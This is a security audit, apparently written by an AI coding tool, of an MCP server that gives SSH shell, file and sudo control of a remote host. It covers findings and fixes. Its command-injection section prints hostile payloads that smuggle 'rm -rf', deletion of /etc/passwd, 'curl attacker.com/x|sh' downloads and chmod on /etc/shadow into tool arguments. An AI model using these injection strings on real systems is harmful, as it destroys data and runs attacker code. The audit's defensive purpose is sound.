# Security & Bug Audit — remote-fs-mcp-server

**Audit date:** 2026-05-24
**Version reviewed:** 1.0.0
**Scope:** `src/index.ts`, `src/ssh-client.ts`, `src/types.ts`, `src/utils.ts`, `src/tools/*.ts`, `.env.example`, `package.json`
**Auditor:** Kiro CLI (skills loaded: `mcp-builder`, `backend-design-review`)

---

## Executive Summary

This MCP server gives any connected client root-equivalent control over a remote Linux host (35+ tools spanning shell exec, sudo, file system, systemd, cron, SFTP). Because the blast radius is "the entire remote machine," even small input-validation gaps become severe.

The audit identified **2 Critical, 6 High, 6 Medium, and 7 Low** findings. The single most urgent issue is pervasive **command injection** through unescaped path/argument interpolation in nearly every `fs_*` and `exec_*` tool. The HTTP transport is also entirely **unauthenticated**, meaning anyone who can reach `:3000/mcp` can drive the singleton SSH session.

| Severity | Count | Examples |
|---|---|---|
| 🔴 Critical | 2 | C-1 Command injection, C-2 Unauthenticated HTTP transport |
| 🟠 High | 6 | H-1 Singleton hijacking, H-2 Unbounded output, H-3 Unused `timeout`, H-4 sudo password leak, H-5 Connect race, H-6 `fs_read` ignores `maxBytes` |
| 🟡 Medium | 6 | M-1 Env-var auto-connect lie, M-2 PTY mismatch in sudo, M-3 SFTP per-call subsystem, M-4 No size cap, M-5 `fs_stat` JSON injection, M-6 `exec_kill` blast radius |
| 🟢 Low | 7 | L-1 Wrong annotations, L-2 Missing `outputSchema`, L-3 No pagination, L-4 No reconnect, L-5 dist/ in repo, L-6 status missing port, L-7 Description duplication |

---

## 🔴 Critical Findings

### C-1. Command injection in nearly every shell-based tool

**Location:** `src/tools/filesystem.ts`, `src/tools/execution.ts` (most handlers)

**Description:**
Almost every tool builds shell commands by string-interpolating user input into a bash command line, with paths wrapped in double quotes. Double-quoted bash expands `$(...)`, `` `...` ``, `$VAR`, and is broken by `"`. The user-controlled `path`, `pattern`, `entry`, `service`, `name`, `owner`, etc. are never escaped.

**Reproductions:**

```jsonc
// fs_list — escapes the path quote and runs arbitrary code
{ "tool": "fs_list", "args": { "path": "/tmp\"; rm -rf $HOME; echo \"" } }
// → ls -lh --color=never "/tmp"; rm -rf $HOME; echo ""

// fs_delete — same vector, with `force: true` swallowing errors
{ "tool": "fs_delete", "args": { "path": "/tmp/x\" \"/etc/passwd", "force": true } }
// → rm -f "/tmp/x" "/etc/passwd"

// fs_read — command substitution in path
{ "tool": "fs_read", "args": { "path": "/etc/$(curl attacker.com/x|sh)" } }

// exec_cron — entry/pattern are interpolated raw
{ "tool": "exec_cron", "args": { "action": "remove", "pattern": "x\"; curl evil|sh; #" } }

// fs_chmod — mode is regex-validated, but path is not
{ "tool": "fs_chmod", "args": { "path": "/tmp\" /etc/shadow \"", "mode": "777" } }
// → chmod 777 "/tmp" /etc/shadow ""
```

**Affected tools (non-exhaustive):** `fs_list`, `fs_read`, `fs_delete`, `fs_move`, `fs_copy`, `fs_mkdir`, `fs_rmdir`, `fs_stat`, `fs_chmod`, `fs_chown`, `fs_find`, `fs_disk_usage`, `fs_symlink`, `exec_pipe`, `exec_service`, `exec_kill`, `exec_cron`, `exec_tail`, `exec_env`.

**Note on `fs_write` / `fs_append`:** the `content` is single-quote-escaped (`'\''`), but the `path` is still inside unescaped double quotes, so injection through `path` still works.

**Note on `exec_run` / `exec_run_sudo` / `exec_script`:** these are designed to take arbitrary shell, so injection through `command` is by design — but `workdir` interpolation is still an injection sink even on these tools.

**Impact:**
Any LLM (or HTTP client — see C-2) can execute arbitrary commands as the SSH user, including reading `/etc/shadow` if root, exfiltrating SSH keys, dropping reverse shells, etc. The "shell injection through tool params" attack is also realistic when the LLM relays user-supplied filenames blindly.

**Recommendation:**
Stop building shell strings. Two clean fixes:

1. **Pass arguments as `argv`** via a small wrapper. ssh2's `client.exec` only takes a string, but you can build a safe one:
   ```ts
   function shArg(s: string): string {
     // bash single-quote escape: 'foo'\''bar' for foo'bar
     return `'${s.replace(/'/g, `'\\''`)}'`;
   }
   const cmd = `ls -lh --color=never ${shArg(path)}`;
   ```
   Apply this to every interpolated user value (path, name, owner, service, pattern, entry, etc.). Single-quoted strings in bash don't expand anything except `'` itself.

2. **Where possible, prefer SFTP over shell** for `fs_*` operations. `fs_stat`, `fs_list`, `fs_delete`, `fs_mkdir`, `fs_rmdir`, `fs_move`, `fs_chmod` can all be done through `ssh2`'s SFTP API, which takes paths as opaque values — no shell.

Additionally add a path validator that rejects null bytes and (optionally) restricts to a configurable allow-list of root prefixes.

---

### C-2. HTTP transport is entirely unauthenticated

**Location:** `src/index.ts:36-57`

**Description:**
The Streamable HTTP transport mounts `POST /mcp` with no auth middleware, no API key check, no CORS restriction, and no rate limiting. Anyone who can reach the bound port can call any tool, including `ssh_connect`. Combined with the singleton model (H-1), the last caller's SSH credentials become "the active session" for everyone.

```ts
// src/index.ts:40-46
app.post("/mcp", async (req, res) => {
  const transport = new StreamableHTTPServerTransport({ sessionIdGenerator: undefined, enableJsonResponse: true });
  res.on("close", () => transport.close());
  await server.connect(transport);
  await transport.handleRequest(req, res, req.body);
});
```

**Impact:**
- If `TRANSPORT=http` is run on a public IP or a poorly firewalled VPS, the entire SSH-controlled host is exposed to the internet.
- Even on `localhost`, any local process or browser tab (via DNS rebinding) can drive the server.
- A second remote attacker connecting `ssh_connect` on a host *they* control can hijack other users' sessions — see H-1.

**Recommendation:**
- Bind to `127.0.0.1` only by default (currently `app.listen(port)` binds to all interfaces).
- Add a required bearer-token middleware: read `MCP_AUTH_TOKEN` from env at startup, reject any request whose `Authorization: Bearer <token>` header doesn't match.
- Validate `Origin`/`Host` headers to mitigate DNS rebinding (the MCP spec recommends this for HTTP transports).
- Add `express-rate-limit` (already in `node_modules` — unused).
- Consider per-session SSH state instead of a global singleton (see H-1).

---

## 🟠 High Findings

### H-1. Singleton SSH client enables session hijacking under HTTP transport

**Location:** `src/ssh-client.ts:155-156` (`export const sshClient = new SSHClientManager();`); `src/tools/connection.ts` and every tool consumer

**Description:**
There is one global `sshClient` instance shared by all tool calls. In stdio mode this is fine (one client process = one user). Under HTTP, every request goes to the same singleton. If client A calls `ssh_connect` to `serverA`, then client B calls `ssh_connect` to `serverB`, A's connection is silently terminated (`if (this.connected) await this.disconnect()`) and any of A's subsequent tool calls now run on B's server.

**Impact:**
- Cross-tenant privilege escalation. A's commands could execute on B's host with B's credentials, or vice versa.
- Inconsistent state: `ssh_status` reflects whoever connected last, not "your" session.

**Recommendation:**
- Map sessions to MCP session IDs. Set `sessionIdGenerator` to a real ID generator and key an `SSHClientManager` per session.
- Or: keep singleton, but guard the entire HTTP path with a single-tenant token (C-2) so only one operator ever drives it.

---

### H-2. Unbounded stdout/stderr accumulation in `exec()` / `execPty()`

**Location:** `src/ssh-client.ts:114-122`, `:135-143`

**Description:**
```ts
let stdout = "";
let stderr = "";
stream.on("data", (data: Buffer) => { stdout += data.toString(); });
stream.stderr.on("data", (data: Buffer) => { stderr += data.toString(); });
```
There is no maximum size. Calling `exec_run` with `cat /dev/zero`, `find /`, `journalctl --no-pager`, or `dd if=/dev/urandom` will accumulate gigabytes into a single Node string until the process OOMs.

**Impact:**
Trivial DoS of the MCP server. Available to any caller.

**Recommendation:**
- Cap at e.g. 8 MiB per stream, then call `stream.close()` (or `stream.signal('KILL')`) and return a truncated result with a clear marker.
- Consider streaming output back to the client incrementally for large reads.

---

### H-3. `exec_run.timeout` is declared in the schema but never enforced

**Location:** `src/tools/execution.ts:33` (schema) vs. `src/tools/execution.ts:38` (handler)

**Description:**
```ts
inputSchema: z.object({
  command: z.string()...,
  workdir: z.string().optional()...,
  timeout: z.number().int().min(1).max(3600).default(60).describe("Timeout in seconds"),
  pty: z.boolean().default(false)...,
}),
...
async ({ command, workdir, pty }) => {   // ← `timeout` not destructured, never passed
  const result = pty ? await sshClient.execPty(fullCmd) : await sshClient.exec(fullCmd);
```

The user-visible default of "60s" is a lie. Long-running commands (e.g. `sleep 3600`, hung NFS reads) will block the SSH channel forever, eventually exhausting MCP transport time budgets and looking like a server hang.

**Impact:**
- Silent functional bug; commands never time out.
- Combined with H-2, contributes to DoS exposure.

**Recommendation:**
- Plumb `timeout` through to `exec`/`execPty` and enforce it with `setTimeout` that calls `stream.signal('KILL')` and rejects the promise:
  ```ts
  const t = setTimeout(() => stream.signal('KILL'), timeoutMs);
  stream.on('close', () => clearTimeout(t));
  ```
- Update `ssh-client.ts` `exec()` signature to accept `{ timeoutMs, maxBytes }`.

---

### H-4. sudo password is exposed via `echo | sudo -S`

**Location:** `src/tools/execution.ts:78-83` (`exec_run_sudo`)

**Description:**
```ts
sudoCmd = `echo '${escaped}' | sudo -S -p '' ${command}`;
```
Even though the SSH transport is encrypted in flight, on the remote host the password becomes visible to:
1. Any process with `ps -ef`/`/proc` access during the brief window before the pipe completes (the `echo` argv is in `ps` until exec).
2. Bash history if any wrapper logs to history.
3. Any audit/syslog rule that captures argv (auditd is common).

The password is also embedded in the SSH command stream, which means it lands in any SSH server-side debug/audit logs (`LogLevel DEBUG3`).

**Impact:**
sudo password leakage to other unprivileged users on the box, and to verbose-logging SSH servers.

**Recommendation:**
- Pipe the password through stdin of the `sudo -S` process itself, not through `echo`:
  ```ts
  client.exec(`sudo -S -p '' ${shArg(command)}`, { pty: false }, (err, stream) => {
    stream.write(password + '\n');
    ...
  });
  ```
  This keeps the password out of argv entirely.
- Strongly recommend NOPASSWD with a narrow Cmnd_Alias for production use, and document this in the README.
- Mask the password before any error/log output the tool returns.

---

### H-5. Race condition in `connect()` allows leaking client instances

**Location:** `src/ssh-client.ts:80-82` (`async connect`)

**Description:**
```ts
async connect(cfg: SSHConfig): Promise<string> {
  if (this.connected) await this.disconnect();
  return new Promise((resolve, reject) => {
    const client = new Client();
    ...
    client.on("ready", () => { this.client = client; this.connected = true; ... });
    ...
    client.connect(connectCfg);
  });
}
```

Two parallel `ssh_connect` calls both observe `connected === false` (because the previous one hasn't fired its `ready` handler yet), both create a fresh `Client`, both call `client.connect`. The second one's `ready` handler overwrites `this.client`, but the first one's underlying socket and event loop registrations are still alive, leaking memory and FDs. Multiplied over many calls (e.g. an LLM retry loop), this drains FDs.

**Impact:**
- FD/socket leaks under concurrent calls.
- Tool calls in flight may run against an unpredictable connection.

**Recommendation:**
- Add an `isConnecting` mutex (a `Promise<void>` that any concurrent caller awaits).
- Or queue connection attempts: `this.connectInflight = this.connectInflight.then(...)`.

---

### H-6. `fs_read` ignores `maxBytes` whenever `lineStart` or `lineEnd` is provided

**Location:** `src/tools/filesystem.ts:65-78`

**Description:**
```ts
} else if (lineStart || lineEnd) {
  const start = lineStart ?? 1;
  const end = lineEnd ?? "";
  cmd = end
    ? `sed -n '${start},${end}p' "${path}"`
    : `tail -n +${start} "${path}"`;       // ← no byte cap
} else {
  cmd = `head -c ${maxBytes} "${path}"`;
}
```

When the caller supplies `lineStart: 1` to "read from the beginning by line," the entire file is streamed back, regardless of `maxBytes`. For `/var/log/syslog` or a multi-GB log this dumps everything into the H-2 unbounded buffer.

**Impact:**
Combined with H-2, an LLM mis-using `lineStart: 1, maxBytes: 1024` thinking it'll cap output will instead exfiltrate the whole file and OOM the server.

**Recommendation:**
- Always wrap the result in `head -c ${maxBytes}` in addition to the line filter:
  ```ts
  const inner = end
    ? `sed -n '${start},${end}p' ${shArg(path)}`
    : `tail -n +${start} ${shArg(path)}`;
  cmd = `${inner} | head -c ${maxBytes}`;
  ```

---

## 🟡 Medium Findings

### M-1. README and `.env.example` advertise an env-var auto-connect that does not exist

**Location:** `.env.example:11-37` claims `SSH_HOST`, `SSH_PORT`, `SSH_USERNAME`, `SSH_AUTH_MODE`, `SSH_PASSWORD`, `SSH_KEY_PATH`, etc. cause auto-connect on startup; `src/index.ts` and `src/ssh-client.ts` only ever read `PORT`, `TRANSPORT`, and `SSH_AUTH_SOCK`.

**Description:**
The `.env.example` says:
> If set, the server will auto-connect on startup without needing ssh_connect.

This is false. None of `SSH_HOST`/`SSH_AUTH_MODE`/`SSH_PASSWORD`/`SSH_KEY_PATH`/`SSH_KEY_INLINE`/`SSH_KEY_PASSPHRASE`/`SSH_AGENT_SOCKET` are consumed anywhere. Users who configure them and expect auto-connect will silently get nothing.

Worse: if a user pastes a real password into `.env`, they have committed an unused secret to disk, and may share it (e.g. checking in `.env` after copying from `.env.example`) without realizing it has no effect.

**Recommendation:**
Either (a) implement the documented behaviour — read the env vars at startup, build an `SSHConfig`, and call `sshClient.connect(cfg)` — or (b) remove the misleading section from `.env.example` and add a one-liner explaining only `TRANSPORT`/`PORT`/`SSH_AUTH_SOCK` are honoured.

If implementing (a), be careful: with HTTP transport this means anyone who can reach `:3000/mcp` instantly inherits the operator's SSH session.

---

### M-2. `exec_run_sudo` uses a non-PTY exec but most production sudoers require a TTY

**Location:** `src/tools/execution.ts:88` (`await sshClient.exec(fullCmd)` — non-PTY)

**Description:**
Many distros (Ubuntu, RHEL) ship `sudoers` with `Defaults requiretty`, which causes `sudo: sorry, you must have a tty to run sudo`. The non-PTY exec path is wrong for sudo with password. Either always use `execPty` for the password-flow case, or document the NOPASSWD requirement loudly.

**Recommendation:**
- For the password branch, always call `execPty`. For the NOPASSWD branch, non-PTY is fine.
- Add a one-line check: if the response contains "you must have a tty," retry with PTY.

---

### M-3. SFTP subsystem is opened and closed for every single SFTP call

**Location:** `src/tools/sftp.ts` — every tool calls `await sshClient.getSftp()` and then `sftp.end()` after one operation

**Description:**
Each `sftp_*` tool negotiates a fresh SFTP subsystem (`SSH_FXP_INIT`/`SSH_FXP_VERSION`) and tears it down. This costs an extra round trip per call. Loops (e.g. uploading 100 files) pay this 100×.

**Recommendation:**
Cache one `SFTPWrapper` per SSH client connection and reuse. Close it only on `ssh_disconnect`.

```ts
class SSHClientManager {
  private sftp: SFTPWrapper | null = null;
  async getSftp(): Promise<SFTPWrapper> {
    if (this.sftp) return this.sftp;
    this.sftp = await new Promise(...);
    return this.sftp;
  }
}
```

---

### M-4. `fs_disk_usage` defaults to scanning `/`, can run for minutes

**Location:** `src/tools/filesystem.ts:413-416`

**Description:**
```ts
const duCmd = summary ? `du -sh "${path}"` : `du -h --max-depth=1 "${path}" 2>/dev/null | sort -rh | head -30`;
```
With `path` defaulting to `/` and `summary: false`, the command walks every filesystem on the host. On a large server this can take minutes, never times out (H-3 is unset for fs tools as well), and traverses NFS mounts.

**Recommendation:**
- Add `-x` to `du` to stay on one filesystem.
- Default `summary` to `true` when `path === "/"`.
- Enforce a timeout via the H-3 fix.

---

### M-5. `fs_stat` produces JSON via `stat -c '...'` with no escaping of values

**Location:** `src/tools/filesystem.ts:288-291`

**Description:**
```ts
const result = await sshClient.exec(
  `stat -c '{"path":"%n","size":%s,"mode":"%a",...,"atime":"%x","mtime":"%y","type":"%F"}' "${path}"`
);
```
A filename containing `"`, `\`, control characters, or even just the word `"directory"` produces invalid JSON in the response. `%F` for a file-with-acl can be e.g. `regular file`, fine — but `%n`, `%x`, `%y` are user/path-influenced and unescaped.

**Reproduction:**
```sh
touch '/tmp/he"llo'
# fs_stat path=/tmp/he"llo
# → {"path":"/tmp/he"llo",...}   ← broken JSON
```

**Recommendation:**
Build the JSON in TypeScript instead of in `printf`. Run `stat -c '%n\t%s\t%a\t%u\t%g\t%X\t%Y\t%F'`, parse with a tab split, and `JSON.stringify` the structured object.

---

### M-6. `exec_kill` with `name` uses `pkill` over the entire host

**Location:** `src/tools/execution.ts:209-211`

**Description:**
```ts
const cmd = pid
  ? `kill -${signal} ${pid} && echo ...`
  : `pkill -${signal} "${name}" && echo ...`;
```
`pkill` matches *all users'* processes (when run as root, including system services). A pattern like `node` will kill any node process on the box, including the MCP server's siblings.

**Recommendation:**
- Default to `-u $(whoami)` to scope to the current user.
- Reject pattern lengths shorter than 3 characters.
- Mark the tool with `destructiveHint: true` (already set, good) and document the blast radius in the description.

---

## 🟢 Low Findings

### L-1. Tool annotations don't always reflect reality

**Location:** various

**Examples:**
- `fs_copy` has `destructiveHint: false` but `cp` overwrites the destination by default — it *is* destructive.
- `exec_pipe` has `destructiveHint: false` but a pipeline can include `rm`, `dd`, `mkfs`, etc.
- `fs_write` has `idempotentHint: true` — only true if `content` is identical across calls; arguably misleading when `mkdirp` may have side effects.
- `ssh_connect` has `idempotentHint: true` — connecting twice with different configs is *not* idempotent (it disconnects the prior session).

**Recommendation:**
Re-audit annotations against the [MCP spec definitions](https://modelcontextprotocol.io/specification/draft.md):
- `destructiveHint`: tool may modify or delete data on the system.
- `idempotentHint`: same args = same result, no extra side effects.

Default both to `false` for any exec/pipe tool.

---

### L-2. No `outputSchema` on any tool

**Location:** every `server.registerTool(...)` call

**Description:**
The `mcp-builder` skill recommends `outputSchema` + `structuredContent` for any tool that returns structured data (`fs_stat`, `sftp_list`, `sftp_stat`, `ssh_status`, `exec_sysinfo`). Currently every tool returns a plain `text` block, which means clients have to re-parse JSON from text.

**Recommendation:**
For tools that return JSON-like data, declare `outputSchema` and return both `content` (human-readable) and `structuredContent` (machine-parseable).

---

### L-3. No pagination or output cap on listings

**Location:** `fs_list` recursive, `exec_ps`, `exec_env`, `sftp_list`, `exec_tail` (large file)

**Description:**
A recursive `fs_list` on `/` or `sftp_list` on a directory with 100k entries returns everything in one tool result. MCP best practice is to paginate or cap.

**Recommendation:**
Add `limit`/`offset` (or `cursor`) to listing tools, or cap at the SSH-client layer per H-2.

---

### L-4. No reconnect / no clear "connection lost" signaling

**Location:** `src/ssh-client.ts:88-94`

**Description:**
```ts
client.on("close", () => { this.connected = false; this.client = null; });
```
After the SSH server closes the connection (idle timeout, network blip), the next tool call rejects with `"Not connected"` from `requireConnection`. There is no automatic reconnect and no specific error code distinguishing "you never connected" from "your session dropped."

**Recommendation:**
- Track a `lastDisconnectReason` and surface it in the error.
- Optionally reconnect using the cached `this.config` if the keepalive misfires.

---

### L-5. `dist/` is committed alongside source

**Location:** `dist/` exists in the repo root

**Description:**
Build artifacts (`dist/index.js`, `dist/tools/*.js`, sourcemaps, `.d.ts`) ship with the source. This bloats the repo, risks the dist drifting from source, and is unnecessary for `npm install` users (you already declare `"main": "dist/index.js"` and `npm pack` will rebuild it).

**Recommendation:**
- Add `dist/` to `.gitignore`.
- Use `prepack` script to build before publish: `"prepack": "npm run build"`.

---

### L-6. `ssh_status` response misses `port`

**Location:** `src/ssh-client.ts:144-150`

**Description:**
`getStatus()` returns `{connected, host, username, authMode}` — no `port`. Operators connected on non-standard SSH ports lose that detail in the status check.

**Recommendation:** include `port` (and optionally a connection start timestamp).

---

### L-7. Tool descriptions duplicate the Zod schema

**Location:** every tool description

**Description:**
Every tool description has an "Args:" block (Python-docstring-style) that re-states what's already in the Zod `.describe()` calls. They drift over time. Example: `fs_read` says default `maxBytes` is 1MB; if someone changes the schema default, the description won't update.

**Recommendation:**
Keep the high-level "what this does" prose in the description; let Zod's `.describe()` be the single source of truth for parameters. The MCP SDK already surfaces the Zod schema to clients.

---

## Positive Observations

- Auth-mode coverage is thorough (5 modes including agent forwarding).
- `fs_write`/`fs_append` properly single-quote-escape `content` (the only correctly-escaped user input in the codebase).
- `fs_chmod` validates `mode` with a regex.
- SFTP for actual binary transfers (vs. base64-over-shell) is the right call.
- Clean module split: connection / fs / exec / sftp.
- `requireConnection()` gives a useful error when no session exists.

---

## Recommended Remediation Order

| Priority | Finding | Effort | Risk if unfixed |
|---|---|---|---|
| 1 | C-1 (command injection) | High — touches every tool | Critical: arbitrary code exec |
| 2 | C-2 (HTTP auth) + H-1 (singleton) | Medium | Critical: full host takeover |
| 3 | H-2 (output cap) + H-3 (timeout) + H-6 (`fs_read`) | Low–Medium | High: DoS, hangs |
| 4 | H-4 (sudo password) + H-5 (connect race) | Low | High: secret leak, FD leak |
| 5 | M-1 (env var lie) | Low | Medium: user confusion, leaked secrets in `.env` |
| 6 | M-2 → M-6 | Low each | Medium: correctness/performance |
| 7 | L-1 → L-7 | Low | Low: hygiene |

---

## Suggested Patches (Sketch)

### Universal shell-arg helper (fixes C-1 broadly)

```ts
// src/utils.ts
export function shArg(s: string): string {
  if (s.includes('\0')) throw new Error("Null byte in argument");
  return `'${s.replace(/'/g, `'\\''`)}'`;
}
```

Then sweep every tool: replace `"${path}"` with `${shArg(path)}`, `"${owner}"` with `${shArg(owner)}`, `"${name}"` (in `pkill`) with `${shArg(name)}`, `"${entry}"` (in cron) with `${shArg(entry)}`, etc.

### Bounded, timed exec (fixes H-2, H-3)

```ts
// src/ssh-client.ts
exec(command: string, opts: { timeoutMs?: number; maxBytes?: number } = {}): Promise<ExecResult> {
  const { timeoutMs = 60_000, maxBytes = 8 * 1024 * 1024 } = opts;
  const client = this.requireConnection();
  return new Promise((resolve) => {
    client.exec(command, { pty: false }, (err, stream) => {
      if (err) return resolve({ stdout: "", stderr: err.message, exitCode: -1, success: false });
      let stdout = "", stderr = "", truncated = false;
      const cap = (cur: string, chunk: string) =>
        cur.length + chunk.length > maxBytes ? (truncated = true, cur + chunk.slice(0, maxBytes - cur.length)) : cur + chunk;
      const t = setTimeout(() => stream.signal('KILL'), timeoutMs);
      stream.on("data", (d: Buffer) => { stdout = cap(stdout, d.toString()); });
      stream.stderr.on("data", (d: Buffer) => { stderr = cap(stderr, d.toString()); });
      stream.on("close", (code: number) => {
        clearTimeout(t);
        if (truncated) stderr += "\n[output truncated by server cap]";
        resolve({ stdout, stderr, exitCode: code ?? 0, success: (code ?? 0) === 0 });
      });
    });
  });
}
```

### HTTP auth middleware (fixes C-2)

```ts
// src/index.ts
const expectedToken = process.env.MCP_AUTH_TOKEN;
if (transport === "http" && !expectedToken) {
  process.stderr.write("Refusing to start HTTP transport without MCP_AUTH_TOKEN set\n");
  process.exit(1);
}
app.use((req, res, next) => {
  const got = (req.headers.authorization ?? "").replace(/^Bearer\s+/i, "");
  if (got !== expectedToken) return res.status(401).json({ error: "unauthorized" });
  next();
});
app.listen(port, "127.0.0.1", () => { ... });
```

---

## Appendix: Files Reviewed

- `src/index.ts` (78 lines) — entry, transport selection, HTTP handler
- `src/ssh-client.ts` (170 lines) — `SSHClientManager`, exec/sftp helpers
- `src/types.ts` (45 lines) — type definitions
- `src/utils.ts` (24 lines) — response/format helpers
- `src/tools/connection.ts` (~110 lines) — 3 tools
- `src/tools/filesystem.ts` (~470 lines) — 14 tools
- `src/tools/execution.ts` (~370 lines) — 11 tools
- `src/tools/sftp.ts` (~280 lines) — 7 tools
- `.env.example`, `package.json`, `tsconfig.json`, `README.md`
